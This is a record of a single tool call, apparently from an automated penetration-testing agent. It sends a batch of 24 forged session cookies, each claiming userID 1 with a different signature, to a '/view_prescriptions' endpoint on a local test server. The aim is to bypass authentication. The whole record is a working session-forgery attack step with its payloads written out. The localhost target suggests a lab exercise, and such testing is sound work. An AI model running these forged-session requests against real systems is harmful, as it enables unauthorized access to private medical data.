# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"带 Cookie header 批量测试伪造 session","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"include-code":"200,301,302","max-requests":24,"packet":"GET /view_prescriptions HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0\r\nCookie: session={{params(t)}}\r\n\r\n","variables":{"t":["eyJ1c2VySUQiOjF9.aw0lsQ.gqVXFcPiezi5hu-B28RPHFrotuI","eyJ1c2VySUQiOjF9.aw0lsQ.G49tXErGE594pQi0DhdMYHAwEOg","eyJ1c2VySUQiOjF9.aw0lsQ.CO6EnHfjncfRjm4FnGIllTOD0uI","eyJ1c2VySUQiOjF9.aw0lsQ.Gs019ZEdyPFqQV1iNi2kJig3lC8","eyJ1c2VySUQiOjF9.aw0lsQ.SyvA2ahet4ax20sDDRMXkTtV8OA","eyJ1c2VySUQiOjF9.aw0lsQ.13CGLrqnERNapf5ErzUhzYXE9Nc","eyJ1c2VySUQiOjF9.aw0lsQ.fj-Tu8SJgI4Blza2GWVwahidTnY","eyJ1c2VySUQiOjF9.aw0lsQ.SMR-_at-Uez2Ruq8Txb4g-lXZu8","eyJ1c2VySUQiOjF9.aw0lsQ.JFv9tE6kvxOnvTFmPn_WGh33DXE","eyJ1c2VySUQiOjF9.aw0lsQ.acFOjc1v3TdZ2Ke_gXIr3vbQXCg","eyJ1c2VySUQiOjF9.aw0lsQ.hJoArBru2XNi79AMzAe6ipL3y2A","eyJ1c2VySUQiOjF9.aw0lsQ.MHKTY6Rmr6tsvAzDDuNJ6AGVhB4","eyJ1c2VySUQiOjF9.aw0lsQ.BBPCTG5YtI6WrK8Wm68cXZnsSfY","eyJ1c2VySUQiOjF9.aw0lsQ.WLdlKnRDF8_7fGDXBvP2tCvvVRY","eyJ1c2VySUQiOjF9.aw0lsQ.gB7UXHOB3W-_b_LgnYl61aCAiPI","eyJ1c2VySUQiOjF9.aw0lsQ.SLdpAqB3mXECkdZZsQKyJzKIfcY","eyJ1c2VySUQiOjF9.aw0lsQ.YfPLNnvqm3RMl70HGPJMdqmWPGs","eyJ1c2VySUQiOjF9.aw0lsQ.IQjsNPkwZcyshB8BeRmYQqNYFLA","eyJ1c2VySUQiOjF9.aw0lsQ.mzM_MMRQMuMLrQ8b3McEnqB-a-s","eyJ1c2VySUQiOjF9.aw0lsQ.rytNfPT8KyKjMOaO3vDFXPTbbDU","eyJ1c2VySUQiOjF9.aw0lsQ.Uem4PNnkYIIN6ArIF69_ZPmVQGg","eyJ1c2VySUQiOjF9.aw0lsQ.k_eOHjVJzZLEc5MJ26Q0vMnIsIc","eyJ1c2VySUQiOjF9.aw0lsQ.g9mCLJ6KncXcRRKjvFMm2bcWe5c","eyJ1c2VySUQiOjF9.aw0lsQ.gyIlZVLa1u1hwqH8xQBL67Zijy4"]}},"identifier":"test_forged_sessions_packet"}
```

